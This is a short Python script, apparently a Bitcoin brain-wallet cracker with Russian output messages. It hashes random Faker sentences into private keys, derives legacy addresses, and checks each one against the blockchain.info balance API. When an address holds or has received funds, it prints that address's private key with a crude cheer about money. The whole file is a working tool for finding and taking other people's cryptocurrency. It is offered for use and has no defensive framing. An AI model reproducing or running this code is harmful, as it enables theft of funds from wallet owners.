# [T]k9)}q_u*F{:,4(YE>,=D8jb=%#*{z
                 
# [T]k9)}q_u*F{:,4(YE>,=D8jb=%#*{z










from faker import Faker

import hashlib
import base58
import ecdsa
import requests
import string
import random

counter = 0
fake = Faker()

def generate_password(length):
    characters = string.ascii_letters + string.digits + string.punctuation
    password = ''.join(random.choice(characters) for _ in range(length))
    return password

def generate_private_key(words: str) -> str:
    return hashlib.sha256(words.encode()).hexdigest()

def generate_public_key(private_key: str) -> str:
    return b"\x04" + ecdsa.SigningKey.from_string(bytes.fromhex(private_key), curve=ecdsa.SECP256k1).verifying_key.to_string()

def generate_p2pkh_address(public_key: bytes) -> str:
    return base58.b58encode(b"\x00" + hashlib.new("ripemd160", hashlib.sha256(public_key).digest()).digest() + hashlib.sha256(hashlib.sha256(b"\x00" + hashlib.new("ripemd160", hashlib.sha256(public_key).digest()).digest()).digest()).digest()[:4]).decode()

def get_balance_and_transactions(address: str) -> dict:
    try:
        response = requests.get(f"https://blockchain.info/balance?active={address}")
        response.raise_for_status()
        data = response.json()

        address_info = data[address]
        return {
            "final_balance": address_info["final_balance"],
            "n_tx": address_info["n_tx"],
            "total_received": address_info["total_received"],
        }
    except requests.exceptions.RequestException as e:
        return {"error": f"Ошибка при запросе: {e}"}
    except KeyError:
        return {"error": "Адрес не найден или данные недоступны."}

def main(x,counter):
    private_key = generate_private_key(x)
    

    public_key = generate_public_key(private_key)
    

    p2pkh_address = generate_p2pkh_address(public_key)
    counter+=1
    
    balance_info = get_balance_and_transactions(p2pkh_address)
    if balance_info["final_balance"]>0 or balance_info["total_received"]>0:
        print("Legacy (P2PKH):", p2pkh_address)
        print("Сгенерированный публичный ключ:", public_key.hex())
        print("Сгенерированный приватный ключ:", private_key)
        print("ЕБАТЬ ДЕНЬГИ")
        print("Баланс:", balance_info["final_balance"], "сатоши")
        print("Количество транзакций:", balance_info["n_tx"])
        print("Всего получено:", balance_info["total_received"], "сатоши")
        print("СЛОВО-",x)
        return False,counter
    return True,counter
x=True
while x:
    a=fake.sentence().lower()[0:-1]
    print(a)
    x,counter=main(a,counter)
print("STOP")